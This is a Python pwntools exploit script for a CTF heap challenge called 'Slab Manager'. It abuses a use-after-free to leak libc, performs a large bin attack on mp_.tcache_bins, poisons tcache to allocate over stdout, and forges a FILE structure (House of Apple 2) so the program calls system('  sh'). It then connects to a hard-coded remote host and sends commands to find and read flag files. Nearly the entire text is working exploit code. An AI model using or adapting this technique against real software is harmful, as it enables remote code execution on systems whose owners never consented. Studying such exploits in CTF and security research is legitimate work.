#!/usr/bin/env python3
"""
Slab Manager - Snyk FTF 2026 PWN (Medium)

Vulnerability: Use-After-Free in deleteSlab (pointer not zeroed after free)
Technique: Large bin attack (bk_nextsize) + tcache poison + stdout overwrite (House of Apple 2)
Target: Ubuntu 22.04, glibc 2.35-0ubuntu3.11

Binary: No PIE, Full RELRO, Canary, NX
Heap: malloc sizes 0x500-0x1000 (all bypass tcache normally)

Key offsets (glibc 2.35):
  main_arena      = libc + 0x21ac80
  unsorted_bin    = libc + 0x21ace0
  mp_.tcache_bins = libc + 0x21a3c8
  _IO_2_1_stdout_ = libc + 0x21b780
  _IO_wfile_jumps = libc + 0x2170c0
  system          = libc + 0x50d70

Exploit flow:
  1. Libc leak via unsorted bin UAF
  2. Heap leak + sort chunk C into large bin
  3. Large bin attack (bk_nextsize path, unchecked "smallest" insertion)
     → overwrite mp_.tcache_bins with heap address
     This makes tcache accept ANY chunk size (0x520 maps to tc_idx=80)
  4. Tcache poisoning: free 2 chunks, corrupt next → point to stdout
     Allocate twice: second allocation returns _IO_2_1_stdout_
  5. Write fake wide_data + vtable to heap chunk
  6. Overwrite stdout FILE struct with fake FILE:
     vtable = _IO_wfile_jumps, _wide_data = heap, _mode = 0
  7. Binary's next printf() triggers:
     _IO_wfile_xsputn → _IO_wfile_overflow → _IO_wdoallocbuf →
     _wide_vtable->__doallocate(stdout) = system(stdout) = system("  sh")
"""

from pwn import *
import sys

context.arch = 'amd64'
context.log_level = 'info'

HOST = '129.212.160.155'  # Remote CTF server
PORT = 42767              # Remote port
# HOST = 'localhost'      # Local testing
# PORT = 10003            # Local port

LIBC_PATH = '/tmp/slab-libc.so.6'
UNSORTED_BIN_OFFSET = 0x21ace0
MP_TCACHE_BINS = 0x21a3c8
STDOUT_OFFSET = 0x21b780       # Correct: pwntools confirms _IO_2_1_stdout_ symbol + _flags=0xfbad2084
WFILE_JUMPS_OFFSET = 0x2170c0
SYSTEM_OFFSET = 0x50d70

slab_sizes = {}

def conn():
    return remote(HOST, PORT)

def create(io, idx, size):
    slab_sizes[idx] = size
    io.sendlineafter(b'> ', b'1')
    io.sendlineafter(b'slab: ', str(idx).encode())
    io.sendlineafter(b'slab: ', str(size).encode())

def read_slab(io, idx):
    """Read slab content. Uses write() syscall so exact size bytes follow the header."""
    io.sendlineafter(b'> ', b'2')
    io.sendlineafter(b'slab: ', str(idx).encode())
    io.recvuntil(b'Content of Slab:\n')
    size = slab_sizes.get(idx, 0x510)
    return io.recvn(size, timeout=5)

def write_slab(io, idx, data):
    """Write data to slab. Pads to exact slab size."""
    io.sendlineafter(b'> ', b'3')
    io.sendlineafter(b'slab: ', str(idx).encode())
    size = slab_sizes.get(idx, 0x510)
    io.send(data.ljust(size, b'\x00'))

def delete(io, idx):
    io.sendlineafter(b'> ', b'4')
    io.sendlineafter(b'slab: ', str(idx).encode())

def exploit():
    libc = ELF(LIBC_PATH)
    io = conn()
    io.recvuntil(b'allocator!')

    # ================================================================
    # Phase 1: Leak libc via unsorted bin UAF
    # ================================================================
    log.info("Phase 1: Leaking libc...")

    create(io, 0, 0x510)   # A (chunk 0x520)
    create(io, 1, 0x500)   # B (barrier, prevents top consolidation)

    delete(io, 0)           # A → unsorted bin; slabs[0] still valid (UAF)
    data = read_slab(io, 0) # UAF read: fd/bk point to unsorted_bin
    fd = u64(data[:8])
    libc_base = fd - UNSORTED_BIN_OFFSET
    assert libc_base & 0xfff == 0, f"Bad libc base: {hex(libc_base)}"
    libc.address = libc_base

    stdout_addr = libc_base + STDOUT_OFFSET
    wfile_jumps = libc_base + WFILE_JUMPS_OFFSET
    mp_tcache_bins_addr = libc_base + MP_TCACHE_BINS
    system_addr = libc_base + SYSTEM_OFFSET

    log.success(f"Libc base: {hex(libc_base)}")
    log.info(f"stdout: {hex(stdout_addr)}")
    log.info(f"system: {hex(system_addr)}")
    log.info(f"mp_.tcache_bins: {hex(mp_tcache_bins_addr)}")
    log.info(f"_IO_wfile_jumps: {hex(wfile_jumps)}")

    # ================================================================
    # Phase 2: Heap leak + sort chunk C into large bin
    # ================================================================
    log.info("Phase 2: Heap leak + large bin setup...")

    # Reclaim A from unsorted bin. slabs[0] and slabs[2] both point to A.
    create(io, 2, 0x510)   # Takes A back from unsorted; slabs[0]=slabs[2]=A

    create(io, 3, 0x520)   # C (chunk 0x530) — LARGER, will be in large bin
    create(io, 4, 0x500)   # D (barrier between C and E)
    create(io, 5, 0x510)   # E (chunk 0x520) — SMALLER than C, same large bin
    create(io, 6, 0x500)   # F (barrier after E)

    # Free C and A. Both go to unsorted bin.
    # Order matters: C first so it's behind A in unsorted list.
    delete(io, 3)           # C → unsorted
    delete(io, 0)           # A → unsorted (slabs[2] still points to A for UAF)

    # UAF read on A: when 2 chunks in unsorted bin, A->fd = C
    data0 = read_slab(io, 0)
    chunk_c = u64(data0[:8])  # A->fd = address of chunk C
    log.success(f"Chunk C address: {hex(chunk_c)}")

    # Allocate 0x510 (chunk 0x520): malloc traverses unsorted bin.
    # A (0x520) is exact match → returned. C (0x530) gets sorted to large bin.
    create(io, 7, 0x510)   # Returns A; C sorted into large bin

    # Verify C is in large bin via UAF read (slabs[3] still points to C)
    data_c = read_slab(io, 3)
    c_fd = u64(data_c[:8])
    c_bk = u64(data_c[8:16])
    c_fd_ns = u64(data_c[16:24])
    c_bk_ns = u64(data_c[24:32])
    log.info(f"C in large bin: fd={hex(c_fd)} bk={hex(c_bk)}")
    log.info(f"  fd_nextsize={hex(c_fd_ns)} bk_nextsize={hex(c_bk_ns)}")

    # C is the only chunk in its large bin, so:
    # C->fd = bin, C->bk = bin, C->fd_nextsize = C, C->bk_nextsize = C

    # Compute heap addresses
    heap_base = chunk_c - 0xcc0  # C's offset from heap base
    chunk_a = heap_base + 0x290  # A is the first user chunk after tcache_perthread
    chunk_a_ud = chunk_a + 0x10  # A's user data
    chunk_e = chunk_c + 0x530 + 0x510  # E is after C + barrier D
    log.info(f"Heap base: {hex(heap_base)}")
    log.info(f"Chunk A userdata: {hex(chunk_a_ud)}")
    log.info(f"Chunk E: {hex(chunk_e)}")

    # ================================================================
    # Phase 3: Large bin attack → overwrite mp_.tcache_bins
    # ================================================================
    log.info("Phase 3: Large bin attack (bk_nextsize path)...")

    # ATTACK: Corrupt C->bk_nextsize via UAF write.
    # When E (smaller, 0x520) is sorted into C's large bin (0x530):
    #   Path A fires (E is smallest):
    #     fwd = bin_header
    #     victim(E)->bk_nextsize = fwd->fd->bk_nextsize = C->bk_nextsize
    #     victim->bk_nextsize->fd_nextsize = victim
    #     → *(C->bk_nextsize + 0x20) = E
    #
    # Set C->bk_nextsize = mp_tcache_bins - 0x20
    # → *(mp_tcache_bins - 0x20 + 0x20) = *(mp_tcache_bins) = E
    # mp_.tcache_bins = chunk_E (huge value → tcache accepts any size)

    target = mp_tcache_bins_addr - 0x20
    log.info(f"Corrupting C->bk_nextsize = {hex(target)}")
    log.info(f"Will write E ({hex(chunk_e)}) to mp_.tcache_bins ({hex(mp_tcache_bins_addr)})")

    # UAF write to C (via slabs[3]): preserve fd, bk, fd_nextsize; corrupt bk_nextsize
    payload_c = p64(c_fd) + p64(c_bk) + p64(c_fd_ns) + p64(target)
    write_slab(io, 3, payload_c)

    # Free E → unsorted bin
    delete(io, 5)

    # Trigger: allocate from a DIFFERENT bin range. This forces malloc to traverse
    # unsorted bin. E (0x520) doesn't match 0x610 request, so E gets sorted
    # into the large bin → Path A fires → mp_.tcache_bins overwritten!
    create(io, 8, 0x600)
    log.success(f"Large bin attack done! mp_.tcache_bins = {hex(chunk_e)}")

    # ================================================================
    # Phase 4: Tcache poisoning → allocate at stdout
    # ================================================================
    log.info("Phase 4: Tcache poisoning...")

    # Now mp_.tcache_bins is huge (a heap address), so tcache accepts ANY chunk size.
    # For 0x520 chunks: tc_idx = (0x520 / 0x10) - 2 = 80
    # tcache_perthread_struct.entries[80] is at tcache_perthread + 0x10 + 80*8 = +0x290
    # This might overlap with chunk A's data area — but that's fine, we just need
    # the tcache mechanism to work.

    # 4a. Create a fresh 0x520 chunk X (from top chunk, since bins are messy)
    create(io, 9, 0x510)   # X = malloc(0x510) → 0x520 chunk from top
    log.info("Created X (slot 9)")

    # 4b. Free X → goes to tcache bin 80 (because mp_.tcache_bins is huge)
    delete(io, 9)
    log.info("Freed X into tcache bin 80")

    # 4c. Free A (via slot 7) → tcache bin 80. Chain: A → X
    delete(io, 7)
    log.info("Freed A into tcache bin 80 (chain: A → X)")

    # 4d. UAF write to A (via slot 2, which still points to A):
    #     Corrupt A's tcache next pointer to point to stdout - 0x20.
    #     We target stdout-0x20 (not stdout directly) because tcache_get() does
    #     e->key = 0 which writes 0 at returned_ptr+0x08. If we target stdout,
    #     this corrupts _IO_read_ptr before the binary's puts() can run → crash.
    #     At stdout-0x20, the key write hits stderr._unused2 area → harmless.
    #     Safe-linking: PROTECT_PTR(pos, ptr) = (pos >> 12) ^ ptr
    #
    #     CRITICAL: entries[80] is stored at chunk_a_ud + 0x70 (because bin 80
    #     overflows the normal 64-entry tcache array into chunk_a's data area).
    #     We MUST preserve entries[80] = chunk_a_ud, otherwise write_slab's zero
    #     padding would NULL it out, causing tcache_get to SIGSEGV on NULL deref.
    alloc_target = stdout_addr - 0x20  # 0x20 before stdout (in stderr's tail)
    encoded_target = (chunk_a_ud >> 12) ^ alloc_target
    poison = p64(encoded_target)        # offset 0x00: next pointer (encoded)
    poison += p64(0)                    # offset 0x08: key = 0 (bypass double-free check)
    poison = poison.ljust(0x70, b'\x00')  # pad to offset 0x70
    poison += p64(chunk_a_ud)           # offset 0x70: preserve entries[80] = A!
    write_slab(io, 2, poison)
    log.info(f"Poisoned A->next = PROTECT({hex(alloc_target)}) = {hex(encoded_target)}")
    log.info(f"Preserved entries[80] = {hex(chunk_a_ud)} at offset 0x70")

    # 4e. Pop A from tcache. Now entries[80] = decode(A->next) = stdout - 0x20.
    create(io, 10, 0x510)  # Returns A
    log.info("Popped A from tcache → entries[80] = stdout - 0x20")

    # 4f. Pop (stdout-0x20) from tcache! slabs[11] = stdout - 0x20
    # tcache_get writes e->key=0 at (stdout-0x20)+0x08 = stdout-0x18 (stderr._unused2 — safe)
    create(io, 11, 0x510)  # Returns stdout - 0x20
    log.success(f"Got allocation at stdout-0x20! slabs[11] = {hex(alloc_target)}")

    # ================================================================
    # Phase 5: Write FSOP payload → trigger via printf
    # ================================================================
    log.info("Phase 5: Setting up FSOP (House of Apple 2)...")

    # 5a. Read current BSS content at stdout-0x20 to preserve globals after stdout.
    # CRITICAL: readSlab uses write() syscall (not printf), so it works even though
    # slabs[11] points into libc BSS. However, it does use puts() for the header
    # "Content of Slab:" which goes through stdout (currently intact).
    # After our fake FILE, the BSS contains:
    #   stdout+0xe0: stderr global pointer
    #   stdout+0xe8: stdout global pointer
    #   stdout+0xf0: stdin global pointer
    #   stdout+0xf8: _rtld_global
    # Zeroing these kills system() → must preserve!
    log.info("Reading current BSS content to preserve globals after stdout...")
    original_bss = read_slab(io, 11)  # 0x510 bytes from stdout-0x20
    log.info(f"Read {len(original_bss)} bytes of BSS (stderr tail + stdout + post-stdout globals)")

    # Strategy:
    # - Write fake _IO_wide_data + fake wide_vtable into chunk A (via slot 10)
    # - Write fake FILE struct to stdout itself (via slot 11)
    # - PRESERVE everything after the fake FILE (stdout+0xe0 onwards) from original BSS
    # - When binary calls puts("Slab written successfully.") → stdout's vtable:
    #   _IO_wfile_xsputn → _IO_wfile_overflow → _IO_wdoallocbuf →
    #   _wide_vtable->__doallocate(stdout) = system(stdout) = system("  sh")

    # 5b. Prepare fake _IO_wide_data + wide_vtable in chunk A
    wide_data_addr = chunk_a_ud
    wide_vtable_addr = chunk_a_ud + 0x100

    # Fake _IO_wide_data: need _IO_buf_base = 0 to trigger __doallocate
    fake_wide = b'\x00' * 0x18        # 0x00: read ptrs (don't care)
    fake_wide += p64(0)               # 0x18: _IO_write_base = 0
    fake_wide += p64(0)               # 0x20: _IO_write_ptr = 0
    fake_wide += p64(0)               # 0x28: _IO_write_end = 0
    fake_wide += p64(0)               # 0x30: _IO_buf_base = 0 (NULL → triggers doallocate!)
    fake_wide += p64(0)               # 0x38: _IO_buf_end
    fake_wide += b'\x00' * (0xe0 - len(fake_wide))
    fake_wide += p64(wide_vtable_addr)  # 0xe0: _wide_vtable → our fake vtable
    fake_wide = fake_wide.ljust(0x100, b'\x00')

    # Fake wide vtable: __doallocate is at offset 0x68
    fake_wvt = b'\x00' * 0x68
    fake_wvt += p64(system_addr)      # 0x68: __doallocate → system()

    a_payload = fake_wide + fake_wvt
    log.info(f"Writing fake wide_data + vtable to chunk A ({len(a_payload)} bytes)")
    write_slab(io, 10, a_payload)

    # 5c. Build stdout overwrite payload, preserving BSS after the FILE struct.
    # slabs[11] = stdout - 0x20, write starts 0x20 bytes before stdout.
    # Layout: [0x20 bytes stderr tail] [0xe0 bytes fake FILE] [0x410 bytes PRESERVED BSS]
    lock_addr = chunk_a_ud + 0x200    # Writable zero area for _lock

    # First 0x20 bytes: padding (end of stderr struct)
    file_jumps = libc_base + 0x217600
    prefix = b'\x00' * 0x18           # stderr._unused2 tail
    prefix += p64(file_jumps)         # stderr.vtable (preserve it)

    # Fake FILE struct for stdout (0xe0 bytes)
    fake_file = b''
    fake_file += p32(0x68732020)      # 0x00: _flags = "  sh" (little-endian)
    fake_file += p32(0)               # 0x04: _flags high bits
    fake_file += p64(0)               # 0x08: _IO_read_ptr
    fake_file += p64(0)               # 0x10: _IO_read_end
    fake_file += p64(0)               # 0x18: _IO_read_base
    fake_file += p64(0)               # 0x20: _IO_write_base = 0
    fake_file += p64(1)               # 0x28: _IO_write_ptr = 1 (> write_base → triggers overflow)
    fake_file += p64(0)               # 0x30: _IO_write_end
    fake_file += p64(0)               # 0x38: _IO_buf_base
    fake_file += p64(0)               # 0x40: _IO_buf_end
    fake_file += p64(0)               # 0x48: _IO_save_base
    fake_file += p64(0)               # 0x50: _IO_backup_base
    fake_file += p64(0)               # 0x58: _IO_save_end
    fake_file += p64(0)               # 0x60: _markers
    fake_file += p64(0)               # 0x68: _chain
    fake_file += p32(1)               # 0x70: _fileno = 1 (stdout fd)
    fake_file += p32(0)               # 0x74: _flags2
    fake_file += p64(0)               # 0x78: _old_offset
    fake_file += p16(0)               # 0x80: _cur_column
    fake_file += p8(0)                # 0x82: _vtable_offset = 0
    fake_file += p8(0)                # 0x83: _shortbuf
    fake_file += p32(0)               # 0x84: padding
    fake_file += p64(lock_addr)       # 0x88: _lock → writable zero area
    fake_file += p64(0)               # 0x90: _offset
    fake_file += p64(0)               # 0x98: _codecvt
    fake_file += p64(wide_data_addr)  # 0xa0: _wide_data → our fake wide_data in chunk A
    fake_file += p64(0)               # 0xa8: _freeres_list
    fake_file += p64(0)               # 0xb0: _freeres_buf
    fake_file += p64(0)               # 0xb8: __pad5
    fake_file += p32(0)               # 0xc0: _mode = 0 (fwide sets -1, allows puts→sputn)
    fake_file += b'\x00' * 20         # 0xc4: _unused2[20]
    fake_file += p64(wfile_jumps)     # 0xd8: vtable = _IO_wfile_jumps
    # Total: 0xe0 bytes

    # Combine: prefix + fake_file + PRESERVED original BSS after stdout
    # original_bss[0x100:] is the data after our fake FILE (stdout+0xe0 onwards)
    # This preserves stderr/stdout/stdin global pointers and _rtld_global!
    file_end_offset = 0x20 + 0xe0  # = 0x100 (offset in the 0x510-byte region)
    preserved_tail = original_bss[file_end_offset:]  # 0x410 bytes of original BSS
    full_payload = prefix + fake_file + preserved_tail
    assert len(full_payload) == 0x510, f"Payload size mismatch: {len(full_payload)} != 0x510"

    # Log what we're preserving
    stderr_ptr = u64(preserved_tail[0:8])
    stdout_ptr = u64(preserved_tail[8:16])
    stdin_ptr = u64(preserved_tail[16:24])
    log.info(f"Preserved globals: stderr={hex(stderr_ptr)} stdout={hex(stdout_ptr)} stdin={hex(stdin_ptr)}")

    log.info(f"Writing {len(full_payload)} bytes: 0x20 pad + 0xe0 fake FILE + 0x410 preserved BSS")
    write_slab(io, 11, full_payload)
    log.success("Stdout overwritten with BSS preserved! Next puts() triggers system('  sh')")

    # The binary's writeSlab returns → puts("Slab written successfully.") → FSOP chain:
    #   puts → _IO_sputn → vtable __xsputn → _IO_wfile_xsputn
    #   → _IO_OVERFLOW → _IO_wfile_overflow (CURRENTLY_PUTTING not set)
    #   → _IO_wdoallocbuf (wide_write_base = 0, buf_base = 0)
    #   → _IO_WDOALLOCATE → wide_vtable->__doallocate(fp)
    #   → system(stdout) = system("  sh")
    #   → system() blocks in waitpid() while child sh runs
    #   → SHELL!

    # system("  sh") runs: fork() + exec("/bin/sh", "-c", "  sh")
    # The child runs "sh" which reads commands from stdin (the socket).
    # Parent blocks in waitpid(). We interact with the child.
    sleep(0.5)

    # Send all commands at once for speed over network
    io.sendline(b'id')
    io.sendline(b'find / -name "flag*" -type f 2>/dev/null')
    io.sendline(b'cat /home/ctf/flag.txt 2>/dev/null; cat /flag.txt 2>/dev/null; cat /flag 2>/dev/null')
    io.sendline(b'ls -la /home/ctf/')

    try:
        response = io.recvrepeat(timeout=5)
        log.info(f"Response ({len(response)} bytes):\n{response.decode(errors='replace')}")
        if b'flag{' in response or b'FLAG{' in response:
            # Extract the flag
            import re
            flags = re.findall(rb'[fF][lL][aA][gG]\{[^}]+\}', response)
            for f in flags:
                log.success(f"FLAG: {f.decode()}")
        if b'uid=' in response:
            log.success("SHELL CONFIRMED!")
    except Exception as e:
        log.info(f"Recv error: {e}")

    io.interactive()

if __name__ == '__main__':
    exploit()
